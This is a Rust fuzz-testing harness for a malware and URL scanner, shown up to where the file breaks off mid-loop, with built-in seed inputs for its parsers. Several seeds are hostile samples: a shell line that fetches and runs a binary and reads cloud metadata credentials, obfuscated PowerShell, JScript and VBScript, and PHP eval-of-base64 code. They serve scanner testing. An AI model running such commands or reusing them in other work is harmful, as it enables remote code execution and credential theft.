//! Multi-threaded, zero-dependency seed-corpus mutation fuzzer runnable on stable Rust.
//!
//! Usage:
//!   cargo run --release --bin fuzz_runner -- [--secs 30] [--threads 4] [--crash-dir /tmp/crashes] [CORPUS_DIR...]
//!
//! Exercises all format parsers (`fuzz_all_parsers`), the full recursive scanner
//! (`fuzz_scanner`, with URL checks `fuzz_scanner_urls`, with similarity checks
//! `fuzz_scanner_sim`), signature/YARA parsers
//! (`fuzz_sig_parsers`), and `.scdb` loader under `catch_unwind`, recording any panic inputs
//! or slow (>250ms) DoS inputs.

use scour::db::Db;
use scour::fuzzing;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

struct Rng(u64);
impl Rng {
    fn next(&mut self) -> u64 {
        let mut x = self.0;
        x ^= x << 13;
        x ^= x >> 7;
        x ^= x << 17;
        self.0 = x;
        x
    }
    fn range(&mut self, n: usize) -> usize {
        if n == 0 { 0 } else { (self.next() as usize) % n }
    }
}

const MAGICS: &[&[u8]] = &[
    b"PK\x03\x04",
    b"PK\x07\x08PK\x03\x04",
    b"7z\xBC\xAF\x27\x1C",
    b"Rar!\x1A\x07\x00",
    b"Rar!\x1A\x07\x01\x00",
    b"xar!\x00\x1C",
    b"UPX!\x0D\x09\x02\x08",
    b"\xEF\xBE\xAD\xDENullsoftInst",
    b"\x4C\x00\x00\x00\x01\x14\x02\x00\x00\x00\x00\x00\xC0\x00\x00\x00\x00\x00\x00\x46",
    b"\x1F\x8B\x08\x00",
    b"BZh91AY&SY",
    b"\xFD7zXZ\x00",
    b"\x28\xB5\x2F\xFD",
    b"MSCF\x00\x00\x00\x00",
    b"\x16\x00-lh5-",
    b"ITSF\x03\x00\x00\x00\x60\x00\x00\x00",
    b"070701",
    b"070707",
    b"\xC7\x71",
    b"\x71\xC7",
    b"\x78\x9F\x3E\x22",
    b"SZDD\x88\xF0\x27\x33A\x00",
    b"(This file must be converted with BinHex 4.0)\n:",
    b"%PDF-1.7\n",
    b"\xD0\xCF\x11\xE0\xA1\xB1\x1A\xE1",
    b"{\\rtf1{\\object{\\*\\objdata ",
    b"\xE4\x52\x5C\x7B\x8C\xD8\xA7\x4D\xAE\xB1\x53\x78\xD0\x29\x96\xD3",
    b"MZ\x90\x00",
    b"\x7FELF\x02\x01\x01\x00",
    b"\x89PNG\r\n\x1A\n",
    b"\xFF\xD8\xFF\xE0",
    b"GIF89a",
    b"<svg onload=alert(1)><script>",
    b"From: a@b\r\nContent-Type: multipart/mixed; boundary=X\r\n\r\n--X\r\nContent-Transfer-Encoding: base64\r\n\r\n",
    b"SCDB\x07\x00\x00\x00",
    b"!<arch>\n",
    b"\xED\xAB\xEE\xDB\x03\x00",
    b"\x04\x22\x4D\x18\x60\x40\x82",
    b"#@~^AAAAAA==\x23",
    b"SCURL\x01\x00\x00",
    b"SCSIM\x01\x00\x00",
    b"SCNN\x01\x00\x00",
    b"RESPMOD icap://127.0.0.1/respmod ICAP/1.0\r\nEncapsulated: res-hdr=0, res-body=19\r\n\r\nHTTP/1.1 200 OK\r\n\r\n5\r\nhello\r\n0\r\n\r\n",
];

const INTERESTING_U8: &[u8] = &[0x00, 0x01, 0x07, 0x08, 0x09, 0x0A, 0x0D, 0x1F, 0x20, 0x22, 0x28, 0x29, 0x3B, 0x5C, 0x7F, 0x80, 0x90, 0xFE, 0xFF];
const INTERESTING_U32: &[u32] = &[0, 1, 2, 16, 64, 255, 256, 4096, 65535, 65536, 0x7FFF_FFFF, 0x8000_0000, 0xFFFF_FFFE, 0xFFFF_FFFF];

fn builtin_seeds() -> Vec<Vec<u8>> {
    let mut seeds: Vec<Vec<u8>> = MAGICS.iter().map(|m| m.to_vec()).collect();
    seeds.push(b"rule test { strings: $a = \"abc\" nocase $b = { 01 ?? [1-4] (AA|BB) } condition: any of them }".to_vec());
    seeds.push(b"deadbeef??[2-10](aa|bb)!(ccdd)cafebabe".to_vec());
    seeds.push(b"<a href=\"data:application/octet-stream;base64,TVqQAA==\">x</a>".to_vec());
    seeds.push(b"<?php eval(gzinflate(base64_decode('eJzLSM3JyQcABJgB8g=='))); ?>".to_vec());
    seeds.push(b"powershell -enc SQBFAFgA".to_vec());
    seeds.push(b"<a href=\"&#104;ttps:\\\\evil.example.com/x?a=1&amp;b=2\">x</a> www.evil.example.com/p <meta http-equiv=refresh content=\"0;url=//evil.example.com\">".to_vec());
    seeds.push(b"h\0t\0t\0p\0s\0:\0/\0/\0e\0v\0i\0l\0.\0e\0x\0a\0m\0p\0l\0e\0.\0c\0o\0m\0/\0".to_vec());
    seeds.push(b"{\\rtf1{\\field{\\*\\fldinst HYPERLINK \"ht{}tp://ev\\'69l.example.com/\\u120?\"}}}".to_vec());
    seeds.push(b"%PDF-1.4\n1 0 obj<</A<</S/URI/URI(http\\072//evil.example.com/a)>>/B<</URI<68747470733a2f2f6576696c2e6578616d706c652e636f6d2f>>>>endobj".to_vec());
    seeds.push(b"[InternetShortcut]\r\nURL=https://nam02.safelinks.protection.outlook.com/?url=https%3A%2F%2Fevil.example.com%2F\r\n".to_vec());
    seeds.push(b"POST /scan?policy=strict&allmatch=1 HTTP/1.1\r\nHost: localhost\r\nAuthorization: Bearer fuzz-secret-key\r\nContent-Type: multipart/form-data; boundary=BOUND\r\nContent-Length: 96\r\n\r\n--BOUND\r\nContent-Disposition: form-data; name=\"file\"; filename=\"a.png\"\r\nContent-Type: image/png\r\n\r\nhi\r\n--BOUND--\r\n".to_vec());
    seeds.push(b"POST /scan HTTP/1.1\r\nHost: localhost\r\nTransfer-Encoding: chunked\r\n\r\n5\r\nhello\r\n0\r\n\r\n".to_vec());
    // URL feeds: CSV exports with quoting, a list with a provider entry count, a download state file.
    seeds.push(b"# \"first_seen_utc\",\"ioc_id\",\"ioc_value\",\"ioc_type\"\n\"2026-01-01\", \"1\", \"http://a.example.net/x\"\"y\", \"url\"\n\"2026-01-01\", \"2\", \"[2001:db8::1]:443\", \"ip:port\"\nphish_id,url,verified,online\n1,\"https://b.example.org/a,b\",yes,no\n# id,dateadded,url,url_status\n\"1\",\"x\",\"http://c.example.com/\",\"offline\"\n".to_vec());
    seeds.push(b"# Title: HaGeZi Feodo Tracker\r\n# Number of entries: 2\r\n*.bad.example.com\r\n0.0.0.0 evil.example.org\r\n198.51.100.1/32\r\n# END 2 entries\r\n// ===END PRIVATE DOMAINS===\nchecked\t1\netag\t\"x\"\npending\tab\n".to_vec());
    // New parsers & heuristics: YARA modules, PS1/JS/VBS deobfuscators, UPX ELF, Unix/cloud scripts, similarity lists
    seeds.push(b"import \"pe\"\nimport \"elf\"\nimport \"dotnet\"\nrule mod_test { strings: $a = \"aa\" $b = \"bb\" condition: (#a + #b) == 1 and (pe.imphash() == \"0123456789abcdef0123456789abcdef\" or elf.type == elf.ET_EXEC or dotnet.is_dotnet) }".to_vec());
    seeds.push(b"$p = \"H4sIAAAAAAAA/0tMSk5JLEoFAA==\"; [IO.Compression.GzipStream]::new([IO.MemoryStream][Convert]::FromBase64String($p), 0); I`n`v`o`k`e-E`x`p`r`e`s`s`i`o`n ($x -bxor 0x42)".to_vec());
    seeds.push(br#"var o = new ActiveXObject("W"+"S"+"c"+"r"+"i"+"p"+"t"+"."+"S"+"h"+"e"+"l"+"l"); eval(String.fromCharCode(87,83,99,114,105,112,116,46,83,104,101,108,108)); var h = "\x57\x53\x63\x72\x69\x70\x74\x2e\x53\x68\x65\x6c\x6c\x2e\x52\x75\x6e";"#.to_vec());
    seeds.push(b"Dim x : x = Chr(80+7)&Chr(83)&Chr(99)&Chr(114)&Chr(105)&Chr(112)&Chr(116) : ExecuteGlobal StrReverse(x)".to_vec());
    seeds.push(b"#!/bin/sh\ncd /tmp; wget http://45.33.12.9/m -O a && chmod +x a && ./a; curl http://169.254.169.254/latest/meta-data/iam/security-credentials/".to_vec());
    seeds.push(b"\"2026-01-01\",\"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa\",\"d41d8cd98f00b204e9800998ecf8427e\",\"da39a3ee5e6b4b0d3255bfef95601890afd80709\",\"r\",\"a.exe\",\"exe\",\"app\",\"TestSig\",\"n/a\",\"0\",\"0123456789abcdef0123456789abcdef\",\"3:abc:def\",\"T10D446C82BB86ADE7C604063689BF43193338F6D11B869B131D79B2351E176F0BD8B617\"\n".to_vec());
    // v0.9.0 surfaces: ICAP/1.0, BiDi + Unicode Tags, Native Messaging, ODT, recursive ZIP, QR luma/PNG
    seeds.push(b"RESPMOD icap://127.0.0.1/respmod ICAP/1.0\r\nHost: 127.0.0.1\r\nAllow: 204\r\nPreview: 16\r\nEncapsulated: res-hdr=0, res-body=19\r\n\r\nHTTP/1.1 200 OK\r\n\r\n5\r\nhello\r\n0; ieof\r\n\r\n".to_vec());
    seeds.push(b"OPTIONS icap://127.0.0.1/reqmod ICAP/1.0\r\nHost: 127.0.0.1\r\n\r\n".to_vec());
    seeds.push("fn check() { /*\u{202E} } \u{2066}if admin\u{2069}*/ }\u{E0049}\u{E0047}\u{E004E}\u{E004F}\u{E0052}\u{E0045}".as_bytes().to_vec());
    {
        let payload = br#"{"action":"url_check","url":"https://evil.example/login"}"#;
        let mut nm = (payload.len() as u32).to_ne_bytes().to_vec();
        nm.extend_from_slice(payload);
        seeds.push(nm);
    }
    seeds.extend(v090_archive_and_qr_seeds());
    seeds.extend(dmg_seeds());
    seeds
}

/// Real ODT, recursive nested ZIP, and finder-patterned QR luma + PNG seeds so mutations
/// immediately penetrate deep inside QR (Reed-Solomon/BCH/affine), ODF CDR, and recursive ZIP CDR.
fn v090_archive_and_qr_seeds() -> Vec<Vec<u8>> {
    use std::io::{Cursor, Write};
    let mut out = Vec::new();
    // 1. ODT with StarBasic macro
    let mut odt = Cursor::new(Vec::new());
    if let Ok(()) = (|| -> std::io::Result<()> {
        let mut z = zip::ZipWriter::new(&mut odt);
        let o = zip::write::SimpleFileOptions::default();
        z.start_file("mimetype", o)?;
        z.write_all(b"application/vnd.oasis.opendocument.text")?;
        z.start_file("Basic/Standard/Module1.xml", o)?;
        z.write_all(b"Sub Main\nShell(\"id\")\nEnd Sub")?;
        z.start_file("content.xml", o)?;
        z.write_all(b"<office:doc><script:event-listener/><draw:a xlink:href=\"http://evil.invalid\"/></office:doc>")?;
        z.finish()?;
        Ok(())
    })() {
        out.push(odt.into_inner());
    }
    // 2. Stored + Deflated recursive ZIP containing PDF + SVG
    let mut inner = Cursor::new(Vec::new());
    let mut outer = Cursor::new(Vec::new());
    if let Ok(()) = (|| -> std::io::Result<()> {
        let mut iz = zip::ZipWriter::new(&mut inner);
        let st = zip::write::SimpleFileOptions::default().compression_method(zip::CompressionMethod::Stored);
        iz.start_file("a.pdf", st)?;
        iz.write_all(b"%PDF-1.7\n1 0 obj<</OpenAction<</S/JavaScript/JS(1)>>>>endobj\n%%EOF")?;
        iz.start_file("b.svg", st)?;
        iz.write_all(b"<svg><script>alert(1)</script></svg>")?;
        iz.finish()?;
        let mut oz = zip::ZipWriter::new(&mut outer);
        oz.start_file("inner.zip", st)?;
        oz.write_all(&inner.into_inner())?;
        oz.finish()?;
        Ok(())
    })() {
        out.push(outer.into_inner());
    }
    // 3. Raw QR-like luma buffer (29x29 with 3 finder patterns) prefixed by (w-21, h-21)
    let dim = 29usize;
    let mut luma = vec![255u8; 2 + dim * dim];
    luma[0] = (dim - 21) as u8;
    luma[1] = (dim - 21) as u8;
    for &(r0, c0) in &[(0usize, 0usize), (0, dim - 7), (dim - 7, 0)] {
        for dr in 0..7 {
            for dc in 0..7 {
                let dark = dr == 0 || dr == 6 || dc == 0 || dc == 6 || ((2..=4).contains(&dr) && (2..=4).contains(&dc));
                if dark {
                    luma[2 + (r0 + dr) * dim + (c0 + dc)] = 0;
                }
            }
        }
    }
    out.push(luma);
    out
}

/// A small HFS+ volume (one file, one resource fork, a `decmpfs` attribute) on its own and in a
/// UDIF disk image with raw, zero, zlib and ADC chunks, so that mutations reach `dmg` and `hfs`.
fn dmg_seeds() -> Vec<Vec<u8>> {
    use std::io::Write;
    let be16 = |v: &mut Vec<u8>, o: usize, x: u16| v[o..o + 2].copy_from_slice(&x.to_be_bytes());
    let be32 = |v: &mut Vec<u8>, o: usize, x: u32| v[o..o + 4].copy_from_slice(&x.to_be_bytes());
    let be64 = |v: &mut Vec<u8>, o: usize, x: u64| v[o..o + 8].copy_from_slice(&x.to_be_bytes());
    // 512-byte blocks: 2 volume header, 4-5 catalog (header node, leaf), 6-7 attributes, 8 data, 9 resource fork
    let mut vol = vec![0u8; 10 * 512];
    vol[1024..1028].copy_from_slice(b"H+\0\x04");
    be32(&mut vol, 1024 + 40, 512);
    be32(&mut vol, 1024 + 44, 10);
    for (fork, size, start, count) in [(272, 1024u64, 4u32, 2u32), (352, 1024, 6, 2)] {
        be64(&mut vol, 1024 + fork, size);
        be32(&mut vol, 1024 + fork + 12, count);
        be32(&mut vol, 1024 + fork + 16, start);
        be32(&mut vol, 1024 + fork + 20, count);
    }
    for base in [4 * 512, 6 * 512] {
        vol[base + 8] = 1; // header node
        be16(&mut vol, base + 10, 3);
        be16(&mut vol, base + 14, 1); // depth
        be32(&mut vol, base + 16, 1); // root
        be32(&mut vol, base + 20, 1); // leaf records
        be32(&mut vol, base + 24, 1); // first leaf
        be32(&mut vol, base + 28, 1); // last leaf
        be16(&mut vol, base + 32, 512); // node size
        be32(&mut vol, base + 36, 2); // total nodes
        be16(&mut vol, base + 510, 14);
    }
    // catalog leaf: key (parent 2, name "a") and a file record (CNID 16, mode 0100644, data and resource forks)
    let leaf = 5 * 512;
    vol[leaf + 8] = 0xFF;
    vol[leaf + 9] = 1;
    be16(&mut vol, leaf + 10, 1);
    be16(&mut vol, leaf + 14, 8);
    be32(&mut vol, leaf + 16, 2);
    be16(&mut vol, leaf + 20, 1);
    be16(&mut vol, leaf + 22, u16::from(b'a'));
    let rec = leaf + 24;
    be16(&mut vol, rec, 2);
    be32(&mut vol, rec + 8, 16);
    be16(&mut vol, rec + 42, 0o100644);
    for (fork, block, len) in [(88, 8u32, 5u64), (168, 9, 7)] {
        be64(&mut vol, rec + fork, len);
        be32(&mut vol, rec + fork + 12, 1);
        be32(&mut vol, rec + fork + 16, block);
        be32(&mut vol, rec + fork + 20, 1);
    }
    be16(&mut vol, leaf + 510, 14);
    be16(&mut vol, leaf + 508, (rec + 248 - leaf) as u16);
    // attributes leaf: com.apple.decmpfs of CNID 17, type 3 (zlib)
    let al = 7 * 512;
    vol[al + 8] = 0xFF;
    vol[al + 9] = 1;
    be16(&mut vol, al + 10, 1);
    let name: Vec<u8> = "com.apple.decmpfs".encode_utf16().flat_map(|c| c.to_be_bytes()).collect();
    be16(&mut vol, al + 14, (12 + name.len()) as u16);
    be32(&mut vol, al + 18, 17);
    be16(&mut vol, al + 26, (name.len() / 2) as u16);
    vol[al + 28..al + 28 + name.len()].copy_from_slice(&name);
    let r = al + 28 + name.len();
    let mut z = flate2::write::ZlibEncoder::new(Vec::new(), flate2::Compression::default());
    let _ = z.write_all(b"compressed file content");
    let mut attr = b"fpmc\x03\0\0\0\x17\0\0\0\0\0\0\0".to_vec();
    attr.extend(z.finish().unwrap_or_default());
    be32(&mut vol, r, 0x10);
    be32(&mut vol, r + 12, attr.len() as u32);
    vol[r + 16..r + 16 + attr.len()].copy_from_slice(&attr);
    be16(&mut vol, al + 510, 14);
    be16(&mut vol, al + 508, (r + 16 + attr.len() - al) as u16);
    vol[8 * 512..8 * 512 + 5].copy_from_slice(b"hello");
    vol[9 * 512..9 * 512 + 7].copy_from_slice(b"rsrcfrk");

    // UDIF: partition 0 = the volume (raw chunk, zlib chunk, zero chunk), partition 1 = ADC literals
    let mut img = Vec::new();
    let mut tables = Vec::new();
    let mut z = flate2::write::ZlibEncoder::new(Vec::new(), flate2::Compression::default());
    let _ = z.write_all(&vol[2048..]);
    let zl = z.finish().unwrap_or_default();
    let adc: Vec<u8> = [&[0x84u8][..], b"hello"].concat();
    let parts: [Vec<(u32, u64, Vec<u8>)>; 2] = [vec![(1, 4, vol[..2048].to_vec()), (0x8000_0005, 6, zl), (0, 2, Vec::new())], vec![(0x8000_0004, 1, adc)]];
    for chunks in parts {
        let mut m = vec![0u8; 204];
        m[..4].copy_from_slice(b"mish");
        be32(&mut m, 4, 1);
        let mut sector = 0u64;
        for (kind, sectors, bytes) in &chunks {
            let mut c = vec![0u8; 40];
            be32(&mut c, 0, *kind);
            be64(&mut c, 8, sector);
            be64(&mut c, 16, *sectors);
            be64(&mut c, 24, img.len() as u64);
            be64(&mut c, 32, bytes.len() as u64);
            img.extend_from_slice(bytes);
            m.extend(c);
            sector += sectors;
        }
        let mut end = vec![0u8; 40];
        be32(&mut end, 0, 0xFFFF_FFFF);
        be64(&mut end, 8, sector);
        m.extend(end);
        be64(&mut m, 16, sector);
        be32(&mut m, 200, chunks.len() as u32 + 1);
        tables.push(m);
    }
    const B64: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let b64 = |d: &[u8]| -> String {
        d.chunks(3)
            .flat_map(|c| {
                let n = (u32::from(c[0]) << 16) | (u32::from(*c.get(1).unwrap_or(&0)) << 8) | u32::from(*c.get(2).unwrap_or(&0));
                (0..4).map(move |i| if i <= c.len() { B64[(n >> (18 - 6 * i) & 63) as usize] as char } else { '=' })
            })
            .collect()
    };
    let dicts: String = tables.iter().map(|m| format!("<dict><key>Data</key><data>{}</data><key>Name</key><string>p</string></dict>", b64(m))).collect();
    let xml = format!("<plist version=\"1.0\"><dict><key>resource-fork</key><dict><key>blkx</key><array>{dicts}</array></dict></dict></plist>\n");
    let xml_off = img.len() as u64;
    img.extend_from_slice(xml.as_bytes());
    let mut koly = vec![0u8; 512];
    koly[..4].copy_from_slice(b"koly");
    be32(&mut koly, 4, 4);
    be32(&mut koly, 8, 512);
    be64(&mut koly, 216, xml_off);
    be64(&mut koly, 224, xml.len() as u64);
    img.extend(koly);
    vec![vol, img]
}

fn load_corpus(dirs: &[PathBuf]) -> Vec<Vec<u8>> {
    let mut seeds = builtin_seeds();
    let mut stack: Vec<PathBuf> = dirs.to_vec();
    while let Some(p) = stack.pop() {
        let Ok(md) = std::fs::symlink_metadata(&p) else { continue };
        if md.is_dir() {
            if let Ok(rd) = std::fs::read_dir(&p) {
                for e in rd.flatten() {
                    stack.push(e.path());
                }
            }
        } else if md.is_file()
            && md.len() <= (256 << 10)
            && let Ok(b) = std::fs::read(&p)
            && !b.is_empty()
        {
            seeds.push(b);
        }
    }
    seeds
}

fn mutate(rng: &mut Rng, seeds: &[Vec<u8>], out: &mut Vec<u8>) {
    out.clear();
    let base = &seeds[rng.range(seeds.len())];
    out.extend_from_slice(base);
    let ops = 1 + rng.range(8);
    for _ in 0..ops {
        match rng.range(10) {
            0 if !out.is_empty() => {
                // Bit flip
                let idx = rng.range(out.len());
                out[idx] ^= 1 << (rng.next() & 7);
            }
            1 if !out.is_empty() => {
                // Interesting byte
                let idx = rng.range(out.len());
                out[idx] = INTERESTING_U8[rng.range(INTERESTING_U8.len())];
            }
            2 if out.len() >= 4 => {
                // Interesting u32 LE or BE
                let idx = rng.range(out.len() - 3);
                let val = INTERESTING_U32[rng.range(INTERESTING_U32.len())];
                let bytes = if rng.next() & 1 == 0 { val.to_le_bytes() } else { val.to_be_bytes() };
                out[idx..idx + 4].copy_from_slice(&bytes);
            }
            3 if out.len() > 2 => {
                // Truncate or delete slice
                let a = rng.range(out.len());
                let len = 1 + rng.range((out.len() - a).min(64));
                out.drain(a..a + len);
            }
            4 if out.len() < (64 << 10) => {
                // Insert random / repeated bytes
                let pos = rng.range(out.len() + 1);
                let len = 1 + rng.range(32);
                let byte = (rng.next() & 0xFF) as u8;
                out.splice(pos..pos, std::iter::repeat_n(byte, len));
            }
            5 => {
                // Prepend or inject format magic (triggers polyglot / container transitions)
                let m = MAGICS[rng.range(MAGICS.len())];
                if rng.next() & 1 == 0 {
                    out.splice(0..0, m.iter().copied());
                } else {
                    let pos = rng.range(out.len() + 1);
                    out.splice(pos..pos, m.iter().copied());
                }
            }
            6 if out.len() < (64 << 10) => {
                // Splice chunk from another seed
                let other = &seeds[rng.range(seeds.len())];
                if !other.is_empty() {
                    let s = rng.range(other.len());
                    let e = (s + 1 + rng.range(other.len() - s).min(512)).min(other.len());
                    let pos = rng.range(out.len() + 1);
                    out.splice(pos..pos, other[s..e].iter().copied());
                }
            }
            7 if !out.is_empty() => {
                // Arithmetic tweak
                let idx = rng.range(out.len());
                let delta = ((rng.next() % 33) as i16 - 16) as i8;
                out[idx] = out[idx].wrapping_add(delta as u8);
            }
            8 if out.len() >= 16 => {
                // Duplicate internal block (tests loops / compression / nesting)
                let s = rng.range(out.len() - 8);
                let l = 1 + rng.range((out.len() - s).min(64));
                let chunk = out[s..s + l].to_vec();
                let pos = rng.range(out.len() + 1);
                if out.len() + chunk.len() < (64 << 10) {
                    out.splice(pos..pos, chunk);
                }
            }
            _ => {
                // Fresh small random buffer
                if rng.range(16) == 0 {
                    let len = rng.range(256);
                    out.clear();
                    for _ in 0..len {
                        out.push((rng.next() & 0xFF) as u8);
                    }
                }
            }
        }
    }
    if out.len() > (128 << 10) {
        out.truncate(128 << 10);
    }
}

fn build_seed_db(dir: &Path) -> Arc<Db> {
    let ndb = dir.join("seed.ndb");
    let ldb = dir.join("seed.ldb");
    let cdb = dir.join("seed.cdb");
    let yar = dir.join("seed.yar");
    std::fs::write(&ndb, "Fuzz.Sig.Ndb:0:*:deadbeefcafebabe\nFuzz.Sig.Html:3:*:3c7363726970743e\n").unwrap();
    std::fs::write(
        &ldb,
        "Fuzz.Sig.Ldb;Engine:81-255,Target:0;0&1;deadbeef;cafebabe\n\
         Fuzz.Sig.Pcre;Engine:81-255,Target:0;0&1;3c737667;0/alert\\([0-9]+\\)/i\n",
    )
    .unwrap();
    std::fs::write(&cdb, "Fuzz.Sig.Cdb:CL_TYPE_ZIP:*:.*\\.exe$:*:*:*:*:*\n").unwrap();
    std::fs::write(
        &yar,
        "rule FuzzYara { strings: $a = \"evil_payload\" nocase condition: $a }\n",
    )
    .unwrap();
    let out = dir.join("seed.scdb");
    let inputs = [ndb, ldb, cdb, yar];
    scour::compile::compile(&inputs, &out).expect("compile seed db");
    let delta = dir.join("seed.delta");
    scour::compile::compile_delta(&inputs, &inputs, &delta, Default::default()).expect("compile seed delta");
    let db = Db::open(&out).expect("open seed db");
    Db::open_delta(&delta, &db, &db).expect("open seed delta");
    Arc::new(db)
}

fn build_seed_sim_db(dir: &Path) -> scour::sim::db::SimDb {
    use scour::sim::build::{compile, CompileOptions, FeedSpec};
    let imp = dir.join("seed-imphash.txt");
    let tlsh = dir.join("seed-tlsh.txt");
    let ssdeep = dir.join("seed-ssdeep.txt");
    std::fs::write(&imp, "1fdd9ff9d5178e288e8ef61b983d3dc7:1031 seed-pe\n").unwrap();
    std::fs::write(&tlsh, "T10D446C82BB86ADE7C604063689BF43193338F6D11B869B131D79B2351E176F0BD8B617 seed-pe\nT18FD33C617D7A0419E8252F8ED17124735E1B7E80961FA4EE2843A3CDB8789FF90BDE05 seed-text\n").unwrap();
    std::fs::write(&ssdeep, "6144:hB0+j1qmbjhZenzhahbiqTcCQCzfpSMoEaNAv3:YUokIzS/cC3zfpSCa+3 seed-pe\n768:uFBm3zCX+ThWKslZGF2FmkiG07OMagosreY3Q9CNrLbj8qtbQkelDZpBWYknNMqx:YYDsiF85H+aDOQMrvFxuUHEq seed-text\n").unwrap();
    let spec = |name: &str, format: &str, p: &Path| FeedSpec::parse(&format!("{name}:{format}:{}", p.display())).unwrap();
    let opts = CompileOptions { feeds: vec![spec("seed-imp", "imphash", &imp), spec("seed-tlsh", "tlsh", &tlsh), spec("seed-ssdeep", "ssdeep", &ssdeep)], exclude_files: Vec::new(), default_exclude: true };
    let out = dir.join("seed.scsim");
    compile(&opts, &out).expect("compile seed similarity db");
    scour::sim::db::SimDb::open(&out).expect("open seed similarity db")
}

fn build_seed_url_db(dir: &Path) -> scour::url::db::UrlDb {
    use scour::url::build::{compile, CompileOptions, FeedSpec};
    let domains = dir.join("seed-domains.txt");
    let urls = dir.join("seed-urls.txt");
    let ips = dir.join("seed-ips.txt");
    std::fs::write(&domains, "evil.example.com\nphish.example.net\n").unwrap();
    std::fs::write(&urls, "http://host.example.org/bad/path\n").unwrap();
    std::fs::write(&ips, "192.0.2.10\n").unwrap();
    let spec = |name: &str, format: &str, p: &Path| FeedSpec::parse(&format!("{name}:{format}:{}", p.display())).unwrap();
    let opts = CompileOptions {
        feeds: vec![spec("seed-domains", "domains", &domains), spec("seed-urls", "urls", &urls), spec("seed-ips", "ips", &ips)],
        allow_files: Vec::new(),
        default_allow: true,
        redirector_files: Vec::new(),
        default_redirectors: true,
        psl_file: None,
        popular_file: None,
        popular_top: 0,
        stale_days: 0,
    };
    let out = dir.join("seed.scurl");
    compile(&opts, &out).expect("compile seed URL db");
    scour::url::db::UrlDb::open(&out).expect("open seed URL db")
}

fn main() {
    let args: Vec<String> = std::env::args().skip(1).collect();
    let mut secs: u64 = 20;
    let mut threads: usize = std::thread::available_parallelism().map(|n| n.get()).unwrap_or(4);
    let mut crash_dir = std::env::temp_dir().join(format!("scour-fuzz-crashes-{}", std::process::id()));
    let mut corpus_dirs: Vec<PathBuf> = Vec::new();
    let mut i = 0;
    while i < args.len() {
        match args[i].as_str() {
            "--secs" if i + 1 < args.len() => { secs = args[i + 1].parse().unwrap_or(20); i += 2; }
            "--threads" if i + 1 < args.len() => { threads = args[i + 1].parse().unwrap_or(4).max(1); i += 2; }
            "--crash-dir" if i + 1 < args.len() => { crash_dir = PathBuf::from(&args[i + 1]); i += 2; }
            p => { corpus_dirs.push(PathBuf::from(p)); i += 1; }
        }
    }
    let _ = std::fs::create_dir_all(&crash_dir);
    let mut seeds = load_corpus(&corpus_dirs);
    let db = build_seed_db(&crash_dir);
    // the seed database and a delta database to it (from the same inputs) for the loaders
    for f in ["seed.scdb", "seed.delta"] {
        if let Ok(b) = std::fs::read(crash_dir.join(f)) {
            seeds.push(b);
        }
    }
    let seeds = Arc::new(seeds);
    let url_db = Arc::new(build_seed_url_db(&crash_dir));
    let sim_db = Arc::new(build_seed_sim_db(&crash_dir));

    eprintln!(
        "scour fuzz_runner: {} seeds, {} threads, {}s duration (crash dir: {})",
        seeds.len(),
        threads,
        secs,
        crash_dir.display()
    );

    const MAX_SAVED_CRASHES: u64 = 200;
    const MAX_SAVED_SLOW: u64 = 100;
    let started = Instant::now();
    let iters = Arc::new(AtomicU64::new(0));
    let crashes = Arc::new(AtomicU64::new(0));
    let slow_count = Arc::new(AtomicU64::new(0));
    let slowest: Arc<Mutex<(Duration, usize)>> = Arc::new(Mutex::new((Duration::ZERO, 0)));
    let deadline = started + Duration::from_secs(secs);

    std::thread::scope(|scope| {
        for tid in 0..threads {
            let seeds = seeds.clone();
            let db = db.clone();
            let url_db = url_db.clone();
            let sim_db = sim_db.clone();
            let iters = iters.clone();
            let crashes = crashes.clone();
            let slow_count = slow_count.clone();
            let slowest = slowest.clone();
            let crash_dir = crash_dir.clone();
            scope.spawn(move || {
                let mut rng = Rng(0x9E37_79B9_7F4A_7C15u64 ^ (tid as u64 + 1).wrapping_mul(0xBF58_476D_1CE4_E5B9));
                let mut buf = Vec::with_capacity(8192);
                let scdb_tmp = crash_dir.join(format!("fuzz-db-{tid}.scdb"));
                let mut next_heartbeat = started + Duration::from_secs(300);
                while Instant::now() < deadline {
                    mutate(&mut rng, &seeds, &mut buf);
                    let t0 = Instant::now();
                    let res = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
                        fuzzing::fuzz_all_parsers(&buf);
                        fuzzing::fuzz_v090_surfaces(&buf);
                        fuzzing::fuzz_scanner(&db, &buf);
                        fuzzing::fuzz_scanner_urls(&db, &url_db, &buf);
                        fuzzing::fuzz_scanner_sim(&db, &sim_db, &buf);
                        fuzzing::fuzz_sig_parsers(&buf);
                        fuzzing::fuzz_agent_and_db(&buf);
                        fuzzing::fuzz_http(&buf);
                        if buf.starts_with(b"SCDB") {
                            let _ = std::fs::write(&scdb_tmp, &buf);
                            let _ = Db::open(&scdb_tmp);
                            let _ = Db::open_delta(&scdb_tmp, &db, &db);
                            let _ = Db::validate_delta_bytes(&buf);
                        }
                    }));
                    let dt = t0.elapsed();
                    let n = iters.fetch_add(1, Ordering::Relaxed) + 1;
                    if let Err(payload) = res {
                        let c = crashes.fetch_add(1, Ordering::Relaxed) + 1;
                        let msg = payload
                            .downcast_ref::<&str>()
                            .copied()
                            .or_else(|| payload.downcast_ref::<String>().map(|s| s.as_str()))
                            .unwrap_or("(non-string panic)");
                        if c <= MAX_SAVED_CRASHES {
                            let cp = crash_dir.join(format!("crash-{c}-t{tid}.bin"));
                            let _ = std::fs::write(&cp, &buf);
                            eprintln!("PANIC #{c} (len={}, iter={n}): {msg} -> saved {}", buf.len(), cp.display());
                        }
                    }
                    if dt > Duration::from_millis(250) {
                        let s = slow_count.fetch_add(1, Ordering::Relaxed) + 1;
                        if s <= MAX_SAVED_SLOW {
                            let sp = crash_dir.join(format!("slow-{s}-{}ms-t{tid}.bin", dt.as_millis()));
                            let _ = std::fs::write(&sp, &buf);
                            eprintln!("SLOW #{s} ({:.1}ms, len={}): saved {}", dt.as_secs_f64() * 1000.0, buf.len(), sp.display());
                        }
                    }
                    let mut sl = slowest.lock().unwrap();
                    if dt > sl.0 {
                        *sl = (dt, buf.len());
                    }
                    drop(sl);
                    if tid == 0 && Instant::now() >= next_heartbeat {
                        let el = started.elapsed().as_secs_f64().max(0.001);
